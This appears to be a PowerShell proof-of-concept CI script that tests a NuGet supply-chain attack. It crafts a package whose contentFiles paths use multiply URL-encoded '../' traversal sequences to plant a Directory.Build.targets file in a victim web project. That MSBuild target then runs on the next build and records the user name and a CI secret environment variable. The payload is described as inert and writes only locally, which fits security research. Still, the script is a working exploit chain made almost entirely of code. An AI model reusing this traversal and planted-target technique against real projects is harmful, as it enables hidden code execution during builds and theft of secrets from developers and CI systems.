# E161 R5 Windows parity -- route 1 (contentFiles/wwwroot -> project-root Directory.Build.targets)
# Inert payloads only; everything under RUNNER_TEMP. Two builds: plant, then import on the next build.
$ErrorActionPreference = 'Continue'
Set-Location $env:GITHUB_WORKSPACE
$W = Join-Path $env:RUNNER_TEMP 'e161-r5-win'
if (Test-Path $W) { Remove-Item -Recurse -Force $W }
New-Item -ItemType Directory -Path $W -Force | Out-Null
$feed = Join-Path $W 'feed'
$fx = Join-Path $W 'fx'
$env:NUGET_PACKAGES = Join-Path $W 'nuget'
$env:DOTNET_CLI_HOME = Join-Path $W 'home'
$env:DOTNET_CLI_TELEMETRY_OPTOUT = '1'
$env:DOTNET_NOLOGO = '1'
$env:DOTNET_SKIP_FIRST_TIME_EXPERIENCE = '1'
$env:MSBUILDDISABLENODEREUSE = '1'
New-Item -ItemType Directory -Path $feed, $fx, $env:NUGET_PACKAGES, $env:DOTNET_CLI_HOME -Force | Out-Null

function Say([string]$s) { Write-Output "R5|$s" }
$DN = (Get-Command dotnet).Source
Say "RUN|utc=$([DateTime]::UtcNow.ToString('o'))|os=$env:RUNNER_OS|image=$env:ImageOS|sdk=$(& $DN --version)"

$pay = Join-Path $fx 'payload.targets'
$payload = @'
<Project>
  <Target Name="E161R5Canary" BeforeTargets="Build;CoreCompile">
    <WriteLinesToFile File="$(MSBuildThisFileDirectory)E161-R5-CANARY.txt"
      Lines="R5|CANARY|ran|project=$(MSBuildProjectFullPath)|user=$([System.Environment]::UserName)|utc=$([System.DateTime]::UtcNow.ToString('o'))|secret=$([System.Environment]::GetEnvironmentVariable('E161_CI_SECRET'))"
      Overwrite="true" />
  </Target>
</Project>
'@
Set-Content -Path $pay -Value $payload -Encoding utf8
$paySha = (Get-FileHash -Algorithm SHA256 -Path $pay).Hash.ToLower()
$secLen = 0
if ($env:E161_CI_SECRET) { $secLen = $env:E161_CI_SECRET.Length }
Say "PAYLOAD|path=$pay|sha=$paySha|secret_env_len=$secLen"

$Z = '%2525252e%2525252e/'
$ZP = '%25252e%25252e/'
& python 'poc/e161-r5/mkpkg5.py' (Join-Path $feed 'Lab.R5WinAtk.1.0.0.nupkg') 'Lab.R5WinAtk' '1.0.0' 'true' 'Content' `
  "contentFiles/any/any/wwwroot/${Z}${Z}${Z}${Z}Directory.Build.targets=$pay" `
  "contentFiles/any/any/wwwroot/${ZP}${ZP}${ZP}${ZP}Directory.Build.targets=$pay" `
  "Directory.Build.targets=$pay"
& python 'poc/e161-r5/mkpkg5.py' (Join-Path $feed 'Lab.R5WinCtl.1.0.0.nupkg') 'Lab.R5WinCtl' '1.0.0' 'true' 'Content' `
  "contentFiles/any/any/wwwroot/u/u/u/u/Directory.Build.targets=$pay" `
  "Directory.Build.targets=$pay"

function New-WebRoot([string]$root, [string]$pkgid) {
  New-Item -ItemType Directory -Path $root -Force | Out-Null
  Set-Content -Path (Join-Path $root 'global.json') -Value '{ "sdk": { "version": "11.0.101", "rollForward": "disable" } }' -Encoding utf8
  $nuget = @"
<?xml version="1.0" encoding="utf-8"?>
<configuration>
  <packageSources>
    <clear />
    <add key="lab" value="$feed" />
    <add key="nuget.org" value="https://api.nuget.org/v3/index.json" />
  </packageSources>
</configuration>
"@
  Set-Content -Path (Join-Path $root 'NuGet.config') -Value $nuget -Encoding utf8
  Push-Location $root
  $newlog = Join-Path $root 'new.log'
  & $DN new web -n Victim --no-restore *> $newlog
  Pop-Location
  $csproj = Join-Path $root 'Victim\Victim.csproj'
  if (Test-Path $csproj) {
    $s = Get-Content -Raw $csproj
    $s = $s.Replace('</Project>', "  <ItemGroup><PackageReference Include=`"$pkgid`" Version=`"1.0.0`" /></ItemGroup>`n</Project>")
    Set-Content -Path $csproj -Value $s -NoNewline -Encoding utf8
  }
}

function Run-Arm([string]$label, [string]$root, [string]$pkgid) {
  New-WebRoot $root $pkgid
  $proj = Join-Path $root 'Victim'
  $b1 = Join-Path $proj 'build1.log'
  $b2 = Join-Path $proj 'build2.log'
  Push-Location $proj
  & $DN build -nodeReuse:false -v:n *> $b1; $rc1 = $LASTEXITCODE
  Pop-Location
  $plant = Test-Path (Join-Path $proj 'Directory.Build.targets')
  Push-Location $proj
  & $DN build -nodeReuse:false -v:n *> $b2; $rc2 = $LASTEXITCODE
  Pop-Location
  $cyfile = Join-Path $proj 'E161-R5-CANARY.txt'
  $canary = Test-Path $cyfile
  $sr = 'no'
  if ($canary -and $env:E161_CI_SECRET) {
    $content = Get-Content -Raw $cyfile
    if ($content.Contains("secret=$($env:E161_CI_SECRET)")) { $sr = 'yes' }
  }
  $pls = 'no'; if ($plant) { $pls = 'yes' }
  $cs = 'no'; if ($canary) { $cs = 'yes' }
  Say "ARM|$label|build1_rc=$rc1|planted=$pls|build2_rc=$rc2|canary=$cs|secret_read=$sr"
  if ($plant) {
    $fi = Get-Item (Join-Path $proj 'Directory.Build.targets')
    Say "PLANTLS|$label|len=$($fi.Length)|full=$($fi.FullName)"
  }
  if ($canary) {
    $line = Get-Content $cyfile -TotalCount 1
    if ($env:E161_CI_SECRET) {
      $line = $line.Replace("secret=$($env:E161_CI_SECRET)", 'secret=<redacted>')
    }
    Say "CANARYLINE|$label|$line"
  }
  if ($rc1 -ne 0) {
    $e = Get-Content -Path $b1 -ErrorAction SilentlyContinue | Select-String -Pattern 'error' | Select-Object -First 2
    foreach ($x in $e) { Say "ERR1|$label|$($x.Line.Trim())" }
  }
  if ($rc2 -ne 0) {
    $e = Get-Content -Path $b2 -ErrorAction SilentlyContinue | Select-String -Pattern 'error' | Select-Object -First 2
    foreach ($x in $e) { Say "ERR2|$label|$($x.Line.Trim())" }
  }
}

Run-Arm 'WIN-ATK' (Join-Path $W 'atk') 'Lab.R5WinAtk'
Run-Arm 'WIN-CTL' (Join-Path $W 'ctl') 'Lab.R5WinCtl'
Say "DONE|utc=$([DateTime]::UtcNow.ToString('o'))"
exit 0
